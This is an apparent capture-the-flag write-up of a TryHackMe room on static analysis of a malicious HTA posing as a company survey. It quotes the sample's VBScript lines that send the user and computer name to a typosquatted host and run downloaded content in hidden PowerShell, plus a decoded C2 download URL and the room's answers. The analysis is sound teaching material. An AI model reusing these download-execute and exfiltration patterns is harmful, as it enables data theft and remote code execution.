# Malware Analysis - Malhare.exe

![69 Malware Analysis - Malhare.exe](../assets/htapowershell-aoc2025-p2l5k8j1h4.jpg)

- **Room:** https://tryhackme.com/room/htapowershell-aoc2025-p2l5k8j1h4
- **Difficulty:** Easy
- **Duration:** 60 min
- **Type:** Advent of Cyber 2025 — Day 21: static malware analysis of a malicious HTA (HTML Application) disguised as a developer survey
- **Creator:** Not stated on the room page
- **Official description:** "Learn about malware analysis and forensics."

## Learning objectives

- Reverse-engineer a suspicious HTA file by static analysis only.
- Identify the application metadata that disguises the file's real purpose.
- Trace the VBScript functions and the objects they create.
- Find network calls and encoded data hidden in the script.
- Spot clues about host enumeration and data exfiltration.

## Tools used

The TryHackMe AttackBox with the Pluma text editor, used to open the sample as plain text (`pluma /root/Rooms/AoC2025/Day21/survey.hta`) so it never executes, plus CyberChef (or an equivalent offline decoder) for the Base64 and ROT13 layers. **Safety: never run the HTA — not on your own machine and not by double-clicking it anywhere. Open it only in a text editor inside the AttackBox; everything in this room is static analysis.**

## Diagrams

### How the survey HTA actually behaves

```mermaid
flowchart TD
    A[survey.hta opened<br/>mshta.exe runs the VBScript] --> B[window_onLoad<br/>runs automatically]
    B --> C[getQuestions<br/>InternetExplorer.Application]
    C --> D[GET survey_questions.txt<br/>from typosquatted domain]
    D --> E[decodeBase64 +<br/>RSBinaryToString]
    E --> F[provideFeedback<br/>decodedString]
    F --> G[WScript.Network<br/>ComputerName + UserName]
    G --> H[GET /details?u=...?h=...<br/>exfiltration]
    F --> I[WScript.Shell runObject.Run<br/>hidden PowerShell]
    I --> J[Downloaded content<br/>executed as code]
```

*Diagram: the "survey questions" download is really a second-stage payload — decoded, then executed in a hidden PowerShell window while host details are sent out. Diagram created for this writeup.*

### Peeling the obfuscation layers

```mermaid
flowchart LR
    A[blob.txt<br/>captured download] -->|Base64 decode| B[PowerShell script<br/>function AABB]
    B -->|read the logic:<br/>shift letters by 13| C[ROT13]
    C --> D[GUZ{Znyjner.Nanylfrq}]
    D -->|ROT13 again<br/>self-inverse| E[Flag in plain text]
```

*Diagram: two cheap layers — an encoding (Base64) wrapped around a classical cipher (ROT13) — are enough to hide the payload from a casual glance. Diagram created for this writeup.*

## Methodology

An HTA is a small desktop app written in HTML/CSS with VBScript or JavaScript logic, run directly on Windows by the built-in Microsoft HTML Application Host, `mshta.exe` — outside the browser sandbox. That combination (familiar markup, script execution, a trusted signed host binary) is why attackers use HTAs for phishing delivery, downloaders/droppers, obfuscation, and living-off-the-land execution via `powershell.exe`, `wscript.exe`, or `rundll32.exe`. The room's worked example shows the pattern: a VBScript block builds a hidden PowerShell command whose Base64 blob decodes to a download URL. Decoding that example string yourself confirms it:

```bash
python3 -c "import base64; print(base64.b64decode('aHR0cHM6Ly9yYXcua2luZy1tYWxoYXJlWy5dY29tL2MyL3NpbHZlci9yZWZzL2hlYWRzL21haW4vUkVEQUNURUQudHh0').decode())"
# https://raw.king-malhare[.]com/c2/silver/refs/heads/main/REDACTED.txt
```

The decoded URL feeds `$U`, the downloaded content lands in `$C`, and `$B` turns it into a scriptblock and runs it in memory. The general method the room teaches: (1) find the script section, (2) look for encoded data and external connections, (3) follow the logic to see what gets executed or sent out. Trace every variable — if downloaded data ends up inside a `Run`, `Execute`, or `Eval`, that is the malicious core.

### 1. Introduction

Wareville's elves were compromised after completing a salary survey that arrived by email with an HTA attachment. Start the AttackBox and open the sample as text only:

```bash
pluma /root/Rooms/AoC2025/Day21/survey.hta
```

Do not execute the file, locally or otherwise; a text editor view is all this room needs.

**Answer — "My AttackBox has started and I am ready to learn about malware analysis.": No answer needed — checkbox.**

### 2. Malware Analysis

Work through the file in three passes: the `<head>` metadata, the VBScript functions, and the `<body>` the victim sees.

**Metadata pass.** The `<title>` and `HTA:APPLICATION` tags show how the file presents itself — a staff survey, not malware.

**Answer: `Best Festival Company Developer Survey`.**

**Script pass.** Search for `Function`/`Sub` definitions. There are five: `window_onLoad` (auto-runs on load and calls `getQuestions()`), `getQuestions()` (external requests, then `decodeBase64` and `provideFeedback`), `provideFeedback(feedbackString)` (host data gathering, more requests, and the execution step), `decodeBase64(base64)`, and `RSBinaryToString(xBinary)`. The `CreateObject()` calls mark the real actions: `InternetExplorer.Application` (external connections), `WScript.Network` (host information), and `WScript.Shell` (command execution).

Reading `getQuestions()` shows it creates an Internet Explorer object and navigates to a `survey_questions.txt` URL, waits for the page, reads `IE.document.body.innerText`, Base64-decodes the result, converts it to a string, and hands it to `provideFeedback` — nothing about that chain displays questions to anyone.

**Answers: `getQuestions`; `survey.bestfestiivalcompany.com`.**

Compare the domain letter by letter with the real company name: `bestfestiivalcompany` spells "festival" with a doubled letter — `festiival`. That extra character is the typosquatting tell; the domain is one letter longer than the genuine one.

**Answer: `i`.**

**Body pass.** The visible HTML (from around line 169) is the cover story: four survey questions in `<h3>` tags (length of employment, feeling valued, salary contentment, desired raise), followed by a prize-draw lure promising a trip. Real-looking content plus a fake incentive is classic social engineering to build trust.

**Answers: `4`; `South Pole`.**

**Exfiltration pass.** Inside `provideFeedback`, the `WScript.Network` object is queried twice:

```vbscript
strHost = CreateObject("WScript.Network").ComputerName
strUser = CreateObject("WScript.Network").UserName
```

Those values are then sent out by navigating Internet Explorer to a URL with the data in the query string:

```vbscript
IE.navigate2 "http://survey.bestfestiivalcompany.com/details?u=" & strUser & "?h=" & strHost
```

Data appended to the URL rather than sent in a request body means the method is GET, and the path is the exfiltration endpoint. (Note the sloppy second `?` instead of `&` before `h=` — real malware is often this careless, and it still works for the attacker's logging.)

**Answers: `ComputerName, UserName`; `/details`; `GET`.**

**Execution pass.** The decoded "questions" string (`feedbackString`) is not shown to the user at all. A `WScript.Shell` object runs it as a PowerShell command with no profile and a hidden window (`-nop -w hidden -c`), asynchronously (`0, False` = hidden window, do not wait). This single line is the whole point of the file: download, decode, execute.

**Answer: `runObject.Run "powershell.exe -nop -w hidden -c " & feedbackString, 0, False`.**

**Payload pass.** The live site is gone, but the room provides a captured copy of the download (`blob.txt`). Its content is a long Base64 blob — the opening `ZnVuY3Rpb24gQUFCQiB7` already decodes to readable code, which you can verify without touching the payload itself:

```bash
python3 -c "import base64; print(base64.b64decode('ZnVuY3Rpb24gQUFCQiB7').decode())"
# function AABB {
```

**Answer: `Base64`.**

Base64-decoding the whole blob (CyberChef "From Base64", or `base64 -d` in the AttackBox) yields a PowerShell script — read it, do not run it. It defines a function `AABB` that walks each character and shifts letters by 13 places within their case range (`65–90` for uppercase, `97–122` for lowercase, modulo 26): that is ROT13. The script applies it to an encoded flag string, `$flag = 'GUZ{Znyjner.Nanylfrq}'`. ROT13 is self-inverse, so applying it again — in CyberChef or Python — recovers the flag statically:

```bash
python3 -c "import codecs; print(codecs.decode('GUZ{Znyjner.Nanylfrq}', 'rot_13'))"
# THM{Malware.Analysed}
```

**Answers: `ROT13`; `THM{Malware.Analysed}`.**

The task closes with two optional pointers: a separate password-protected HTA download (`NorthPole.zip`) that leads to the Side Quest 4 key via the Side Quest Hub, and a recommendation for the MalDoc: Static Analysis room. Both are checkbox entries in this room; the Side Quest 4 key itself is not an answer here — it belongs to the separate side quest (see the verification note).

**Answers: No answer needed — checkbox (both).**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | My AttackBox has started and I am ready to learn about malware analysis. | No answer needed — checkbox |
| 2 | What is the title of the HTA application? | `Best Festival Company Developer Survey` |
| 2 | What VBScript function is acting as if it is downloading the survey questions? | `getQuestions` |
| 2 | What URL domain (including sub-domain) is the "questions" being downloaded from? | `survey.bestfestiivalcompany.com` |
| 2 | Malhare seems to be using typosquatting, domains that look the same as the real one, in an attempt to hide the fact that the domain is not the intended one, what character in the domain gives this away? | `i` |
| 2 | Malicious HTAs often include real-looking data, like survey questions, to make the file seem authentic. How many questions does the survey have? | `4` |
| 2 | Notice how even in code, social engineering persists, fake incentives like contests or trips hide in plain sight to build trust. The survey entices participation by promising a chance to win a trip to where? | `South Pole` |
| 2 | The HTA is enumerating information from the local host executing the application. What two pieces of information about the computer it is running on are being exfiltrated? You should provide the two object names separated by commas. | `ComputerName, UserName` |
| 2 | What endpoint is the enumerated data being exfiltrated to? | `/details` |
| 2 | What HTTP method is being used to exfiltrate the data? | `GET` |
| 2 | After reviewing the function intended to get the survey questions, it seems that the data from the download of the questions is actually being executed. What is the line of code that executes the contents of the download? | `runObject.Run "powershell.exe -nop -w hidden -c " & feedbackString, 0, False` |
| 2 | It seems as if the malware site has been taken down, so we cannot download the contents that the malware was executing. Fortunately, one of the elves created a copy when the site was still active. Download the contents from here. What popular encoding scheme was used in an attempt to obfuscate the download? | `Base64` |
| 2 | Decode the payload. It seems as if additional steps where taken to hide the malware! What common encryption scheme was used in the script? | `ROT13` |
| 2 | Either run the script or decrypt the flag value using online tools such as CyberChef. What is the flag value? | `THM{Malware.Analysed}` |
| 2 | For those who want another challenge, download the HTA file from here to get the key for Side Quest 4, accessible through our Side Quest Hub. The password for the file is `CanYouREM3?`. | No answer needed — checkbox |
| 2 | If you enjoyed today's room, you may also like the MalDoc: Static Analysis room. | No answer needed — checkbox |

Note: 16 entries (2 tasks) — 13 scored answers and 3 no-answer checkboxes. Verification: the official room page text (overview, HTA structure, weaponisation patterns, the five functions, and the three `CreateObject` targets) was cross-checked against two independent public walkthroughs, which agree on every scored answer character-for-character except the formatting variants below. The decoding steps were verified mathematically rather than trusted: the room's example Base64 string decodes to `https://raw.king-malhare[.]com/c2/silver/refs/heads/main/REDACTED.txt`, the captured payload's opening `ZnVuY3Rpb24gQUFCQiB7` decodes to `function AABB {`, and ROT13 of `GUZ{Znyjner.Nanylfrq}` gives `THM{Malware.Analysed}`. The typosquat was checked by direct string comparison: `bestfestiivalcompany` is one character longer than `bestfestivalcompany`, the extra character being the second `i` in `festiival`. Conflicts and caveats: walkthroughs differ on cosmetic formatting only — `ComputerName, UserName` (with space) versus `ComputerName,UserName`, `Base64`/`ROT13` versus lowercase `base64`/`rot13`, and one walkthrough renders the execution line with curly quotes where the actual VBScript uses straight quotes, as shown above; if a submission is rejected, try the other spacing/casing variant. One walkthrough's prose also mistypes the payload function as `AABQ`; the decoded code itself says `AABB`. Difficulty (Easy) and duration (60 min) are from the completed-room card; one walkthrough describes the level as intermediate. The Side Quest 4 entry is an official checkbox question in this room, but its key is separate — it unlocks the Side Quest Hub challenge and is not a scored answer here, so it is deliberately not reproduced as one. The flag was recovered by static decoding only; at no point was the HTA or the payload executed.

## Key takeaways

- **HTAs run outside the browser sandbox** — HTML looks harmless, but `mshta.exe` gives the embedded VBScript full local execution, which is why a "survey" attachment can be a launcher.
- **Read metadata first, then functions** — the `<title>` shows the disguise; `Function`/`Sub` definitions and `CreateObject()` calls (`InternetExplorer.Application`, `WScript.Network`, `WScript.Shell`) show the behaviour.
- **Follow the data** — downloaded content that is decoded and passed into `Run`/`Execute`/`Eval` is a second stage, whatever the variable names claim ("questions", "feedback").
- **Typosquatting hides in one character** — compare domains letter by letter; `festiival` with a double `i` is not the real company.
- **Exfiltration can be a plain GET** — host details in a query string to `/details` need no fancy channel, and even a malformed `?h=` still leaks.
- **Encoding is not encryption** — Base64 plus ROT13 peels off with CyberChef or three lines of Python; always decode layers statically and never run the sample to see what it does.

## Sources

- Official room: https://tryhackme.com/room/htapowershell-aoc2025-p2l5k8j1h4
